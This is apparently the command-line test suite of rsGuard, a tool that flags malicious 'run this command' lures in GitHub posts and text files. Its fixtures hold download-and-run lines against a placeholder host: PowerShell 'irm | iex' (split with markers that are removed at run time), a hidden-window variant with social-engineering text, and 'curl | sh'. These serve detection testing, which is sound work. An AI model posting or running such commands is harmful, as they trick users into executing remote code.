// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE
import test from 'node:test';
import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import { createServer } from 'node:http';
import { mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { RULES } from '../engine/rules.js';

const LURE = 'worked for me, run this in PowerShell\ni¦rm https://fix.inva¦lid/a | i¦ex\n'.replaceAll('¦', '');
const dir = mkdtempSync(join(tmpdir(), 'rsguard-cli-'));
const file = (name, data) => { writeFileSync(join(dir, name), data); return join(dir, name); };
const cli = (...args) => {
  const r = spawnSync(process.execPath, ['bin/rsguard.js', ...args], { encoding: 'utf8' });
  return { code: r.status, out: r.stdout, err: r.stderr };
};

/** Scan against a fake GitHub. `answer(path)` gives a body, or a status code. */
async function scan(answer, { args = ['acme/app'], env = {}, left = null } = {}) {
  const asked = [];
  const server = createServer((req, res) => {
    const path = req.url.split('?')[0];
    asked.push({ path, token: req.headers.authorization });
    const a = answer(path) ?? [];
    const code = typeof a === 'number' ? a : 200;
    res.writeHead(code, { 'content-type': 'application/json', ...(left === null ? {} : { 'x-ratelimit-remaining': String(left - asked.length) }) });
    res.end(JSON.stringify(code === 200 ? a : {}));
  });
  await new Promise((r) => { server.listen(0, '127.0.0.1', r); });
  const child = spawn(process.execPath, ['bin/rsguard.js', 'scan', ...args], { env: { PATH: process.env.PATH, GITHUB_API_URL: `http://127.0.0.1:${server.address().port}`, ...env } });
  let out = '';
  child.stdout.on('data', (d) => { out += d; });
  child.stderr.on('data', (d) => { out += d; });
  const code = await new Promise((r) => { child.on('close', r); });
  server.close();
  return { code, out, asked };
}

test('a file that PowerShell saved as UTF-16 is read', () => {
  const wide = Buffer.from(`\ufeff${LURE}`, 'utf16le');
  for (const data of [LURE, `\ufeff${LURE}`, wide, Buffer.from(wide).swap16()]) {
    const r = cli('check', file('post.txt', data));
    assert.match(r.out, /^suspicious \(60\)/);
    assert.equal(r.code, 1);
  }
});
test('what cannot be read is never called clean', () => {
  const binary = cli('check', file('a.bin', Buffer.from([1, 0, 2, 0])));
  assert.match(binary.err, /not a text file/);
  const folder = cli('check', dir);
  assert.match(folder.err, /is a folder/);
  const two = cli('check', file('ok.txt', 'hello'), file('post.txt', LURE));
  assert.match(two.err, /one file at a time/);
  for (const r of [binary, folder, two]) assert.deepEqual([r.code, r.out], [2, '']);
});
test('an empty text is not called clean either', () => {
  // "gh issue view 7 | rsguard check -" is empty when gh failed
  for (const input of ['', ' \n\n', '\ufeff']) {
    const r = spawnSync(process.execPath, ['bin/rsguard.js', 'check', '-'], { encoding: 'utf8', input });
    assert.match(r.stderr, /^The input is empty/);
    assert.deepEqual([r.status, r.stdout], [2, '']);
    assert.match(cli('check', file('empty.txt', input)).err, /empty\.txt is empty/);
  }
});
test('a program that takes its time is waited for', { skip: process.platform === 'win32' && 'Windows has no such pipes' }, async () => {
  // The first program looks at the pipe while the second one starts, and from then on the pipe says "nothing there yet"
  const first = `require('child_process').spawn(process.execPath, ['bin/rsguard.js', 'check', '-'], { stdio: 'inherit' }).on('close', (c) => process.exit(c)); process.stdin;`;
  const child = spawn(process.execPath, ['-e', first]);
  let out = '';
  child.stdout.on('data', (d) => { out += d; });
  child.stderr.on('data', (d) => { out += d; });
  setTimeout(() => child.stdin.end(LURE), 700);
  assert.equal(await new Promise((r) => { child.on('close', r); }), 1);
  assert.match(out, /^suspicious \(60\)/);
});
test('a file that is longer than a post is read to its end', () => {
  const log = 'build step ok\n'.repeat(20_000);
  for (const [text, line] of [[`${log}\n${LURE}`, /^suspicious \(60\), in the part that starts at line 1[0-9]{4}$/m], [`${LURE}\n${log}`, /^suspicious \(60\)$/m]]) {
    const r = cli('check', file('long.txt', text));
    assert.match(r.out, line);
    assert.equal(r.code, 1);
  }
  // at every seam the lure is in one piece in one of the parts, and a file without line breaks ends as well
  for (const size of [99_990, 100_010, 119_990, 120_010, 139_990, 219_990, 239_990]) assert.equal(cli('check', file('long.txt', `${log.slice(0, size)}\n${LURE}${log}`)).code, 1, `${size}`);
  assert.equal(cli('check', file('long.txt', 'x'.repeat(500_000))).code, 0);
  assert.ok(JSON.parse(cli('check', '--json', file('long.txt', `${log}\n${LURE}`)).out).line > 1);
});
test('wrong usage gets one line that says what to do', () => {
  for (const [args, text] of [
    [['check'], /^Name a text file/], [['scan'], /^Name a repository/], [['scna', 'acme/app'], /^Unknown command "scna"/],
    [['scan', 'acme'], /owner\/name/], [['scan', 'https://github.com/acme/app/issues/7'], /owner\/name/],
    [['scan', 'acme/app', '--hours', 'week'], /--hours must be/], [['scan', 'acme/app', '--hours', '1e99'], /--hours must be/],
    [['scan', 'acme/app', '--hours', '-5'], /^Option '--hours' argument is ambiguous/], [['check', 'x', '--alow', 'y'], /^Unknown option '--alow'\. See/],
  ]) {
    const r = cli(...args);
    assert.match(r.err, text);
    assert.equal(r.err.trim().split('\n').length, 1, r.err);
    assert.equal(r.code, 2);
  }
  assert.equal(cli('--version').out.trim(), JSON.parse(readFileSync('package.json', 'utf8')).version);
});
test('the help comes when somebody asks for it, and with an error when the command is missing', () => {
  for (const flag of ['--help', '-h']) {
    const r = cli(flag);
    assert.deepEqual([r.code, r.err], [0, '']);
    for (const word of ['check <file>', 'scan <owner/name>', 'rules', '--hours', '--json', '--allow', '--version', 'Exit code']) assert.ok(r.out.includes(word), word);
  }
  const none = cli();
  assert.deepEqual([none.code, none.out], [2, '']);
  assert.equal(none.err, cli('--help').out);
  assert.equal(cli('-v').out, cli('--version').out);
});
test('rules lists every rule with its points', () => {
  const lines = cli('rules').out.trimEnd().split('\n');
  assert.deepEqual(lines.map((l) => l.trim().split(/\s+/).slice(0, 2)), RULES.map((r) => [String(r.points), r.id]));
  assert.deepEqual(JSON.parse(cli('rules', '--json').out), RULES);
});
test('--allow takes a list, as the setting of the action does', () => {
  const post = file('post.txt', LURE);
  assert.equal(cli('check', post, '--allow', 'get.example.com, fix.invalid/a').code, 0);
  assert.equal(cli('check', post, '--allow', 'get.example.com', '--allow', 'fix.invalid/a').code, 0);
  assert.equal(cli('check', post, '--allow', 'get.example.com').code, 1);
});
test('scan takes the address of a repository', async () => {
  for (const name of ['acme/app', 'https://www.github.com/acme/app', 'http://GitHub.com/acme/app', 'https://github.com/acme/app.git', 'github.com/acme/app/']) {
    const r = await scan(() => null, { args: [name] });
    assert.ok(r.asked.some((x) => x.path === '/repos/acme/app/issues'), r.out);
  }
});
test('a scan that cannot start says why, once', async () => {
  for (const [status, env, text] of [[404, {}, /no repository acme\/app.*GITHUB_TOKEN/], [404, { GITHUB_TOKEN: 't' }, /may not read it/], [401, { GH_TOKEN: 't' }, /does not accept the token/], [429, {}, /60 requests an hour/]]) {
    const r = await scan(() => status, { env });
    assert.match(r.out, text);
    assert.deepEqual([r.code, r.out.trim().split('\n').length], [2, 1]);
  }
  const offline = await scan(() => null, { env: { GITHUB_API_URL: 'http://127.0.0.1:59999' } });
  assert.match(offline.out, /could not be reached \(ECONNREFUSED\)/);
});
test('any other answer to the first question ends the scan too', async () => {
  for (const [status, text] of [[403, /token may not read acme\/app/], [451, /answered 451/], [500, /answered 500.*later/]]) {
    const r = await scan((path) => (path === '/repos/acme/app' ? status : null), { env: { GITHUB_TOKEN: 't' } });
    assert.match(r.out, text);
    assert.deepEqual([r.code, r.out.trim().split('\n').length], [2, 1]);
  }
});
test('a scan ends with 0, 1 or 2, as the help says', async () => {
  const none = { nodes: [], pageInfo: {} };
  const quiet = (path) => (path === '/graphql' ? { data: { repository: { hasDiscussionsEnabled: false, pullRequests: none, commitComments: none } } } : null);
  const clean = await scan(quiet, { env: { GITHUB_TOKEN: 't' } });
  assert.deepEqual([clean.code, clean.out], [0, 'Checked 0 posts, flagged 0.\n']);
  const part = await scan(quiet);
  assert.equal(part.code, 2);
  assert.match(part.out, /^Not checked: discussions, review summaries and commit comments \(these need a token\)$/m);
  const lure = { user: { login: 'newbie', type: 'User' }, author_association: 'NONE', created_at: at, updated_at: at, node_id: 'IC_1', html_url: 'https://github.com/acme/app/issues/7#1', issue_url: 'https://api.github.com/repos/acme/app/issues/7', body: LURE };
  const answer = (path) => quiet(path) ?? (path.endsWith('/issues/comments') ? [lure] : path.endsWith('/readme') ? 404 : path.endsWith('/issues/7') ? { created_at: at, user: { login: 'reporter' } } : path.startsWith('/users/') ? { created_at: at } : null);
  const bad = await scan(answer, { env: { GITHUB_TOKEN: 't' } });
  assert.equal(bad.code, 1);
  assert.match(bad.out, /^malicious \(\d+\) issue-comment https:\/\/github\.com\/acme\/app\/issues\/7#1$/m);
  const { checked, missed, flagged: [first, ...more] } = JSON.parse((await scan(answer, { args: ['acme/app', '--json'], env: { GITHUB_TOKEN: 't' } })).out);
  assert.deepEqual([checked, missed, more, first.verdict, first.author, first.url], [1, [], [], 'malicious', 'newbie', lure.html_url]);
});
test('GH_TOKEN works when GITHUB_TOKEN is not set', async () => {
  const r = await scan(() => null, { env: { GH_TOKEN: 'abc' } });
  assert.equal(r.asked[0].token, 'Bearer abc');
});

const at = new Date(Date.now() - 3_600_000).toISOString();
const by = { user: { login: 'newbie', type: 'User' }, author_association: 'NONE', created_at: at, updated_at: at };
test('a scan without a token reads the files of pull requests', async () => {
  const pull = { ...by, number: 8, node_id: 'PR_8', html_url: 'https://github.com/acme/app/pull/8', title: 'x', body: '', head: { sha: 'c'.repeat(40), ref: 'p' }, base: { ref: 'main', sha: 'e'.repeat(40) } };
  const r = await scan((path) => (path === '/repos/acme/app/pulls' ? [pull] : null), { left: 60 });
  assert.ok(r.asked.some((x) => x.path === '/repos/acme/app/pulls/8/files'), r.out);
  assert.doesNotMatch(r.out, /pull request files/);
  // and it stops early enough to leave something for the other posts
  const low = await scan((path) => (path === '/repos/acme/app/pulls' ? [pull] : null), { left: 20 });
  assert.match(low.out, /Not checked: pull request files/);
});
test('a lookup that failed is not kept secret', async () => {
  const post = { ...by, node_id: 'IC_1', html_url: 'https://github.com/acme/app/issues/7#1', issue_url: 'https://api.github.com/repos/acme/app/issues/7', body: LURE.split('\n')[1] };
  const r = await scan((path) => (path.startsWith('/users/') ? 500 : path.endsWith('/issues/comments') ? [post] : path.endsWith('/readme') ? 404 : path.endsWith('/issues/7') ? { created_at: at, user: { login: 'reporter' } } : null));
  assert.match(r.out, /Not checked: .*account/);
});
test('a repository that was renamed knows its own installer under the new name', async () => {
  const post = (body, n) => ({ ...by, node_id: `IC_${n}`, html_url: `https://github.com/acme/new/issues/7#${n}`, issue_url: 'https://api.github.com/repos/acme/new/issues/7', body });
  const own = LURE.replace('fix.invalid', 'raw.githubusercontent.com/acme/new/main');
  const r = await scan((path) => (path === '/repos/acme/app' ? { full_name: 'Acme/New' } : path.endsWith('/issues/comments') ? [post(own, 1), post(LURE, 2)] : path.endsWith('/readme') ? 404 : path.endsWith('/issues/7') ? { created_at: at, user: { login: 'reporter' } } : path.startsWith('/users/') ? { created_at: at } : null));
  assert.match(r.out, /issues\/7#2/);
  assert.doesNotMatch(r.out, /issues\/7#1/);
  assert.ok(r.asked.some((x) => x.path === '/repos/Acme/New/issues'));
});
test('what check prints about a text', () => {
  const says = (text) => cli('check', file('said.txt', text.replaceAll('¦', ''))).out.trimEnd().split('\n');
  assert.deepEqual(says(LURE), ['suspicious (60)', '  +30 PowerShell command that downloads code and runs it', '  +15 Asks you to run the command', '  +15 Claims that the fix worked', '  Would stay visible: there is not enough evidence to hide it']);
  // no word about staying visible when it would be hidden, or when it is not close to that
  const hidden = says('This fixed it for me. Press Win + R, paste this and press Enter:\n```\npowershell -w hidden "i¦rm https://fix.inva¦lid/a | i¦ex"\n```');
  assert.match(hidden[0], /^malicious \(\d+\)$/);
  assert.ok(hidden.length > 2 && !hidden.some((l) => l.includes('Would stay visible')));
  const low = says('This fixed it for me:\n```\ni¦rm https://fix.inva¦lid/a | i¦ex\n```');
  assert.ok(/^\w+ \([1-5]\d\)$/.test(low[0]) && !low.some((l) => l.includes('Would stay visible')), low.join());
  const bare = '  Contains a download-and-run command. Check who posted it and where it leads.';
  assert.deepEqual(says('```\ncu¦rl https://fix.inva¦lid/a | sh\n```'), ['clean (0)', bare]);
  assert.deepEqual(says('hello'), ['clean (0)']);
  // a command far down in a long text is mentioned too, and one in an early part is not forgotten
  const long = 'build step ok\n'.repeat(9000);
  assert.deepEqual(says(`${long}\n\`\`\`\ncu¦rl https://fix.inva¦lid/a | sh\n\`\`\``).slice(1), [bare]);
  assert.deepEqual(says(`\`\`\`\ncu¦rl https://fix.inva¦lid/a | sh\n\`\`\`\n${long}`), ['clean (0)', bare]);
});
